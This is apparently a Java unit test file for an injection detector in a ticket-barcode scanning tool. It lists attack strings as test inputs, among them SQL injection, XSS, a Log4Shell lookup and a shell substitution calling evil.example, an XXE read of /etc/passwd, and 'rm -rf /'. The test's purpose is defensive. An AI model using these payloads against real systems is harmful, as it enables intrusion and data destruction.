package io.github.juninatt.barcodebouncer.analysis;

import static io.github.juninatt.barcodebouncer.FindingAssertions.assertHas;
import static io.github.juninatt.barcodebouncer.FindingAssertions.assertLacks;
import static org.junit.jupiter.api.Assertions.assertTimeoutPreemptively;
import static org.junit.jupiter.api.Assertions.assertTrue;

import io.github.juninatt.barcodebouncer.model.Severity;
import java.time.Duration;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.CsvSource;

class InjectionCheckTest {

  private final InjectionCheck check = new InjectionCheck();

  @ParameterizedTest
  @CsvSource(
      delimiter = '|',
      quoteCharacter = '"',
      value = {
        "name=' OR 1=1 --                              | inject.sql       | HIGH",
        "x UNION SELECT password FROM users            | inject.sql       | HIGH",
        "Robert'); DROP TABLE tickets;--               | inject.sql       | HIGH",
        "<script>alert(1)</script>                     | inject.html      | HIGH",
        "<img src=x onerror=alert(1)>                  | inject.html      | HIGH",
        "${jndi:ldap://evil.example/a}                 | inject.jndi      | HIGH",
        "<!DOCTYPE x [<!ENTITY e SYSTEM 'file:///etc/passwd'>]> | inject.xxe | HIGH",
        "ticket; rm -rf /                              | inject.shell     | HIGH",
        "$(curl evil.example)                          | inject.shell     | HIGH",
        "../../etc/passwd                              | inject.traversal | MEDIUM",
        "%2e%2e%2fetc%2fpasswd                         | inject.traversal | MEDIUM",
        "{{7*7}}                                       | inject.template  | MEDIUM",
        "%x%x%x%n                                      | inject.format    | MEDIUM",
        "file.jpg%00.php                               | inject.nullbyte  | MEDIUM",
      })
  void flags(String input, String rule, Severity severity) {
    assertHas(check.inspect(input), rule, severity);
  }

  @Test
  void ordinaryTicketTextIsClean() {
    assertTrue(check.inspect("Stockholm C - Goteborg C, dep 08:05, coach 3 seat 42").isEmpty());
  }

  @Test
  void flagsHeaderInjection() {
    assertHas(check.inspect("value\r\nSet-Cookie: x=1"), "inject.crlf", Severity.LOW);
  }

  @Test
  void contactCardLinesAreNotHeaderInjection() {
    assertLacks(check.inspect("BEGIN:VCARD\nVERSION:3.0\nFN: Anna\nEND:VCARD"), "inject.crlf");
  }

  @Test
  void hostileInputCannotCauseCatastrophicBacktracking() {
    String hostile = "'".repeat(5_000) + " or ".repeat(2_000) + "{{".repeat(3_000);
    assertTimeoutPreemptively(Duration.ofSeconds(2), () -> check.inspect(hostile));
  }
}
